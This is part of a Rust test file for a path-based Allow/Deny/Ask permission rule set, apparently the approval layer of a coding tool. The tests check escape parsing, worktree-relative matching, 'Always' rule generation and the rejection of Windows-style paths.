    for (rule, reason) in [(r"Edit(/a\/b)", "`\\`"), (r"Edit(/a\)", "`\\`")] {
        let error = set.add(Source::Repo, Behavior::Allow, rule).unwrap_err();
        assert!(error.contains(reason), "{rule}: {error}");
    }
}

/// Review of A2: deny and ask rules see a worktree path as given too, not only moved onto the root.
#[test]
fn deny_rules_naming_the_worktree_itself_still_match() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    let wt = dir.path().join("wt");
    fs::create_dir_all(&root).unwrap();
    fs::create_dir_all(&wt).unwrap();
    let mut set = RuleSet::new(&root)
        .with_home(Some(dir.path()))
        .with_worktree(&wt);
    set.add(Source::Repo, Behavior::Allow, "Edit").unwrap();
    set.add(
        Source::Repo,
        Behavior::Deny,
        &format!("Edit({}/x)", root_pattern(&wt)),
    )
    .unwrap();
    set.add(Source::Repo, Behavior::Ask, "Edit(~/wt/y)")
        .unwrap();
    assert!(matches!(set.decide(&edit(wt.join("x"))), Decision::Deny(_)));
    assert!(matches!(set.decide(&edit(wt.join("y"))), Decision::Ask(_)));
    assert!(is_allow(&set.decide(&edit(wt.join("z")))));
}

/// Review of A2: a relative path is the worktree's (the root's without one), for rules and for "Always".
#[test]
fn relative_paths_start_at_the_worktree() {
    let r = root();
    let wt = temp().join("gvade-approval").join("wt");
    let mut set = RuleSet::new(&r).with_worktree(&wt);
    set.add(Source::Repo, Behavior::Allow, "Edit(/src/**)")
        .unwrap();
    assert!(is_allow(&set.decide(&edit(PathBuf::from("src/a.rs")))));
    let relative = edit(PathBuf::from("src/a.rs"));
    assert_eq!(set.always_rule(&relative), Ok("Edit(/src/a.rs)".to_owned()));
    assert_eq!(
        RuleSet::new(&r).always_rule(&relative),
        Ok("Edit(/src/a.rs)".to_owned())
    );
}

/// Review of A2: a name that is not UTF-8 gets no "Always" rule (read lossily, two names would share it).
#[cfg(unix)]
#[test]
fn a_path_that_is_not_utf8_has_no_always_rule() {
    use std::os::unix::ffi::OsStrExt;
    let name = std::ffi::OsStr::from_bytes(b"\xff");
    let error = RuleSet::new(&root())
        .always_rule(&edit(root().join(name)))
        .unwrap_err();
    assert!(error.contains("UTF-8"), "{error}");
}

/// Review of A2: only `\*`, `\?`, `\[`, `\]`, `\\` and `\ ` are escapes; a Windows-style path is a notice.
#[test]
fn a_windows_style_rule_is_not_understood() {
    let mut set = RuleSet::new(&root());
    for rule in [r"Edit(C:\Users\me\.env)", r"Read(a\b)"] {
        let error = set.add(Source::Repo, Behavior::Deny, rule).unwrap_err();
        assert!(error.contains("not understood"), "{rule}: {error}");
    }
    for rule in [r"Edit(/a\ )", r"Edit(/a\\b)", r"Edit(/\[x\])", r"Edit(/\?)"] {
        set.add(Source::Repo, Behavior::Deny, rule).unwrap();
    }
}
